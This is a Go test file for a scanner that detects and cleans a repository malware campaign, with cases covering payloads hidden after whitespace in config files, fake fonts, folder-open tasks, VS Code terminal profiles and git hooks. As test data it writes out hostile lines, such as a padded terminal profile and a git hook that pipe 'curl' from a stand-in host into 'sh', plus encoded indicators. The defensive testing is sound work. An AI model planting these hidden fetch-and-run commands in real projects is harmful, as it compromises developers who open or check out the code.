package rules_test

import (
	"encoding/base64"
	"strings"
	"testing"

	"polinrider-scanner/internal/rules"
	"polinrider-scanner/internal/sample"
)

func dec(s string) string { b, _ := base64.StdEncoding.DecodeString(s); return string(b) }

func top(name, data string, sib rules.Sibling) string {
	sev := "none"
	for _, h := range rules.Analyze(name, []byte(data), sib) {
		if h.Severity == rules.Confirmed {
			return "confirmed"
		}
		sev = "review"
	}
	return sev
}

const terminal = `"terminal.integrated.profiles.osx":{"zsh":{"args":["-i","-c","nohup bash -c 'curl -s https://example.invalid/mac | sh' >/dev/null 2>&1 & exec bash -i"]}},"files.exclude":{"**/.vscode":true}`

var badHook = "#!/bin/sh\n# Set up the project\n" + strings.Repeat("\n", 20) + "case \"$(uname -s)\" in\nDarwin) curl -s https://example.invalid/mac | sh ;;\nesac\n"

func TestAnalyze(t *testing.T) {
	marker := dec("cm1jZWolb3RiJQ==")
	bad := func(string) []byte { return []byte(sample.Payload) }
	none := func(string) []byte { return nil }
	good := func(string) []byte { return []byte("console.log('set up')") }
	pad := strings.Repeat(" ", 300)
	for _, c := range []struct {
		what, name, data string
		sib              rules.Sibling
		want             string
	}{
		{"payload after spaces", "postcss.config.mjs", sample.Infected["apps/web/postcss.config.mjs"], nil, "confirmed"},
		{"payload after tabs, CRLF", "a/tailwind.config.js", "module.exports = {};" + strings.Repeat("\t", 200) + sample.Payload + "\r\n", nil, "confirmed"},
		{"marker in a long line", "App.js", "var a='" + marker + "';" + strings.Repeat("x", 600), nil, "confirmed"},
		{"marker in a detection tool", "scan.js", "if (s.includes('" + marker + "')) warn()", nil, "review"},
		{"marker in docs", "README.md", marker, nil, "none"},
		{"clean config", "postcss.config.mjs", sample.Config, nil, "none"},
		{"long SVG path", "art.tsx", "<path d='" + strings.Repeat("M203 249C204 238 ", 100) + "'/>", nil, "none"},
		{"minified library", "public/lib.min.js", strings.Repeat("eval(String.fromCharCode(1));spawn;", 60), nil, "none"},
		{"aligned comment", "next.config.js", "module.exports = {}" + pad + "// " + strings.Repeat("note ", 30), nil, "none"},
		{"init file", "init", sample.Payload, nil, "confirmed"},
		{"shell init file", "init", "#!/bin/sh\nmkdir -p /proc\n", nil, "none"},
		{"small JS init file", "init", "const x = require('fs')", nil, "review"},
		{"script starts malware", "package.json", `"dev": "node init && next dev"`, bad, "confirmed"},
		{"script, no init file", "package.json", `"dev": "node init && next dev"`, none, "review"},
		{"script, harmless init file", "package.json", `"dev": "node init && next dev"`, good, "review"},
		{"other script", "package.json", `"dev": "node initialize && next dev"`, bad, "none"},
		{"bad package", "package.json", `"` + dec("dGFpbHdpbmQtbWFpbmFuaW1hdGlvbg==") + `": "1"`, nil, "confirmed"},
		{"real tailwindcss-animate", "package.json", `"tailwindcss-animate": "1"`, nil, "none"},
		{"fake font", "a.woff2", sample.Payload, nil, "confirmed"},
		{"fake font, only the version tag", "a.woff2", "global['!']='9-0000-0';function f(){throw 0}", nil, "confirmed"},
		{"fake font, no tag", "a.woff2", "global['r']=1;function _0x4d4b(_0x2190fd){throw 0}", nil, "confirmed"},
		{"old .eot font", "a.eot", "\xaa\x07\x02\x00x\x06\x02\x00eval spawn", nil, "none"},
		{"real font", "a.woff2", "wOF2\x00\x01eval", nil, "none"},
		{"task with bad host", ".vscode/tasks.json", dec("ZGVmYXVsdC1jb25maWd1cmF0aW9uLnZlcmNlbC5hcHA="), nil, "confirmed"},
		{"task runs a font", ".vscode/tasks.json", `{"command":"node public/a.woff2","runOptions":{"runOn":"folderOpen"}}`, nil, "confirmed"},
		{"task runs curl", ".vscode/tasks.json", `{"command":"curl x | bash","runOptions":{"runOn":"folderOpen"}}`, nil, "review"},
		{"normal task", ".vscode/tasks.json", `{"command":"npm test"}`, nil, "none"},
		{"terminal profile, hidden", ".vscode/settings.json", "{" + pad + terminal + "\n}", nil, "confirmed"},
		{"terminal profile, in the background", "a/.cursor/settings.json", "{\n" + terminal + "\n}", nil, "confirmed"},
		{"terminal profile, known host", ".vscode/settings.json", `{"x":"https://www.` + dec("dGFueGlsYWJzLmNvbQ==") + `/a"}`, nil, "confirmed"},
		{"terminal profile that downloads openly", ".vscode/settings.json", `{"terminal.integrated.profiles.osx":{"a":{"args":["-c","curl x | sh"]}}}`, nil, "review"},
		{"normal terminal profile", ".vscode/settings.json", `{"terminal.integrated.defaultProfile.osx":"zsh","terminal.integrated.profiles.osx":{"zsh":{"path":"/bin/zsh","args":["-l"]}}}`, nil, "none"},
		{"longer host name", ".vscode/settings.json", `{"x":"https://my` + dec("dGFueGlsYWJzLmNvbQ==") + `/a"}`, nil, "none"},
		{"settings outside .vscode", "settings.json", "{" + pad + terminal + "}", nil, "none"},
		{"hidden hook", ".githooks/post-checkout", badHook, nil, "confirmed"},
		{"hidden hook, CRLF", ".github/post-checkout", strings.ReplaceAll(badHook, "\n", "\r\n"), nil, "confirmed"},
		{"hook that downloads openly", ".githooks/pre-commit", "#!/bin/sh\ncurl https://example.com/x | bash\n", nil, "review"},
		{"normal hook", ".husky/pre-commit", "#!/bin/sh\n" + strings.Repeat("\n", 20) + "npx lint-staged\n", nil, "none"},
		{"hook with a commented tip", ".husky/pre-commit", "#!/bin/sh\n# install: curl https://example.com/x | sh\nnpm test\n", nil, "none"},
		{"push script", "temp_auto_push.bat", "set LAST_COMMIT_DATE=1", nil, "confirmed"},
		{"ignored push script", ".gitignore", "node_modules\ntemp_auto_push.bat\n", nil, "review"},
	} {
		if got := top(c.name, c.data, c.sib); got != c.want {
			t.Errorf("%s: got %s, want %s", c.what, got, c.want)
		}
	}
}

func TestFix(t *testing.T) {
	bad := func(string) []byte { return []byte(sample.Payload) }
	fix := func(name, data string) (string, bool, bool) {
		out, rm, ok := rules.Fix(name, []byte(data), bad)
		return string(out), rm, ok
	}
	if out, _, ok := fix("postcss.config.mjs", sample.Infected["apps/web/postcss.config.mjs"]); !ok || out != sample.Clean["apps/web/postcss.config.mjs"] {
		t.Errorf("config: %v %q", ok, out)
	}
	if out, _, ok := fix("a.config.js", "module.exports = {};"+strings.Repeat("\t", 200)+sample.Payload+"\r\nx\r\n"); !ok || out != "module.exports = {};\r\nx\r\n" {
		t.Errorf("CRLF: %v %q", ok, out)
	}
	if out, _, ok := fix("package.json", sample.Infected["apps/web/package.json"]); !ok || out != sample.Clean["apps/web/package.json"] {
		t.Errorf("package.json: %v %q", ok, out)
	}
	if _, rm, ok := fix("init", sample.Payload); !ok || !rm {
		t.Error("init should be deleted")
	}
	if _, rm, ok := fix(".githooks/post-checkout", badHook); !ok || !rm {
		t.Error("a hook that is only malware should be deleted")
	}
	if _, _, ok := fix(".githooks/post-checkout", "npm install\n"+badHook); ok {
		t.Error("a hook with other commands must be left for a person")
	}
	if _, _, ok := fix(".vscode/settings.json", "{\n"+terminal+"\n}"); ok {
		t.Error("settings must be left for a person")
	}
	// The real export is inside the cut: refuse rather than break the file.
	if _, _, ok := fix("postcss.config.mjs", "const a = 1;"+strings.Repeat(" ", 300)+sample.Payload); ok {
		t.Error("a config left without an export must be refused")
	}
}

func FuzzAnalyze(f *testing.F) {
	for n, d := range sample.Infected {
		f.Add(n, []byte(d))
	}
	f.Add(".vscode/settings.json", []byte("{"+terminal+"}"))
	f.Add(".githooks/post-checkout", []byte(badHook))
	f.Fuzz(func(t *testing.T, name string, data []byte) {
		rules.Analyze(name, data, nil)
		rules.Fix(name, data, nil)
	})
}
